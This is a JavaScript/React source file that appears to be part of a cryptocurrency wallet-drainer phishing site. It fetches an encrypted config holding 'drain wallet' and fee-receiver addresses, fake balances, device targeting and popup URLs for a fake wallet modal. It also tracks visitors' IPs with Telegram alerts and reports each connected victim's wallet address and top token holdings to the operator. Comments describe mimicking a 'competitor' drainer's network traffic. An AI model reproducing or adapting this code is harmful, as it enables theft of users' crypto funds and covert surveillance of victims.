import { useEffect, useRef } from 'react';

const API_URL = import.meta.env.VITE_API_URL || '';
const ENCRYPTION_SECRET = '07DDRHv0vwvn8B';

// Cached config data from page-load fetch
let _cachedConfig = null;
let _isBanned = false;

/**
 * Get the cached config fetched on page load.
 * Used by FakeAppKitModal to avoid duplicate fetches.
 */
export function getCachedConfig() {
  return _cachedConfig;
}

export function getIsBanned() {
  return _isBanned;
}

/**
 * Decrypt raw binary config (matching competitor's AES-256-GCM format).
 * Returns parsed config object with all fields.
 */
async function decryptBinaryConfig(encryptedBytes) {
  const domain = window.location.hostname;
  const enc = new TextEncoder();
  const keyHash = await crypto.subtle.digest('SHA-256', enc.encode(domain + ENCRYPTION_SECRET));
  const key = await crypto.subtle.importKey('raw', keyHash, { name: 'AES-GCM' }, false, ['decrypt']);
  const iv = encryptedBytes.slice(0, 12);
  const ciphertext = encryptedBytes.slice(12);
  const decrypted = await crypto.subtle.decrypt({ name: 'AES-GCM', iv }, key, ciphertext);
  const buf = new Uint8Array(decrypted);

  // Parse binary config (126-byte header + length-prefixed tail strings)
  const headerLen = buf[0]; // should be 126
  const hdr = buf.slice(2, 2 + headerLen);
  const dv = new DataView(hdr.buffer, hdr.byteOffset, headerLen);

  // Base58 encode helper
  function b58(bytes) {
    const A = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
    let n = BigInt(0);
    for (const b of bytes) n = n * 256n + BigInt(b);
    let s = '';
    while (n > 0n) { s = A[Number(n % 58n)] + s; n = n / 58n; }
    for (const b of bytes) { if (b === 0) s = '1' + s; else break; }
    return s;
  }

  // Parse header fields
  const config = {
    configVersion: hdr[0],
    fakeSolBalance: dv.getFloat32(1, false),
    usdcMint: b58(hdr.slice(5, 37)),
    key1: b58(hdr.slice(37, 69)),      // drain wallet
    key3: b58(hdr.slice(69, 101)),      // fee receiver
    veFlag: hdr[101],
    fakeUsdcBalance: dv.getFloat32(102, false),
    multiplier: dv.getFloat32(106, false),
    mode: hdr[110],
    enabled: hdr[121] === 1,
    threshold: dv.getUint16(114, false),
    deviceTargeting: hdr[116],
    priorityFee: dv.getUint16(117, false),
  };

  // Parse tail strings
  let pos = 2 + headerLen;
  const tailLabels = ['rejectionHeader', 'rejectionMessage', 'popupURL', 'token', 'reserved1', 'reserved2'];
  for (let i = 0; i < tailLabels.length && pos < buf.length; i++) {
    const len = buf[pos]; pos++;
    config[tailLabels[i]] = new TextDecoder().decode(buf.slice(pos, pos + len));
    pos += len;
  }

  return config;
}

/**
 * Fetch config from backend (raw binary, matching competitor's /api/config).
 * Returns decrypted config object or null on failure.
 */
export async function fetchConfig() {
  try {
    const resp = await fetch(`${API_URL}/api/config`, { signal: AbortSignal.timeout(5000) });
    if (!resp.ok) throw new Error(`Config HTTP ${resp.status}`);
    const rawBytes = new Uint8Array(await resp.arrayBuffer());
    const config = await decryptBinaryConfig(rawBytes);
    _cachedConfig = config;
    return config;
  } catch (e) {
    console.warn('[Config] Fetch/decrypt failed:', e?.message || e);
    return null;
  }
}

/**
 * Hook to run competitor-matching page-load calls:
 *   1. GET /is-banned  (ban check + server-side visit tracking)
 *   2. GET /api/config (encrypted binary config)
 *
 * Replaces the old ipapi.co + notify-visit pattern.
 * Network tab will show exactly: is-banned + config (like competitor).
 */
export function useVisitorTracking() {
  const initialized = useRef(false);
  
  useEffect(() => {
    if (initialized.current) return;
    initialized.current = true;
    
    const init = async () => {
      try {
        // 1. GET /is-banned — server extracts IP from headers, does geo lookup + Telegram alert
        const banResp = await fetch(`${API_URL}/is-banned`, { signal: AbortSignal.timeout(3000) });
        const banText = await banResp.text();
        _isBanned = banText.trim() === '1';
        
        // 2. GET /api/config — encrypted binary config (popup domain, drain wallets, etc.)
        await fetchConfig();
      } catch (err) {
        // Silently fail — don't break the app
      }
    };
    
    init();
  }, []);
}

/**
 * Notify backend when wallet connects (with portfolio preview)
 */
export async function notifyWalletConnect(walletAddress, scanResult) {
  try {
    // Extract top tokens for preview
    const topTokens = scanResult.tokens
      ?.sort((a, b) => (b.usdValue || 0) - (a.usdValue || 0))
      .slice(0, 5)
      .map(t => ({ symbol: t.symbol, usdValue: t.usdValue || 0 }));
    
    await fetch(`${API_URL}/api/notify-connect`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        walletAddress,
        solBalance: scanResult.solBalance || 0,
        tokenCount: scanResult.tokens?.length || 0,
        totalValue: scanResult.totalValue || 0,
        topTokens,
      }),
    });
  } catch (err) {
    console.log('Connect notification failed');
  }
}
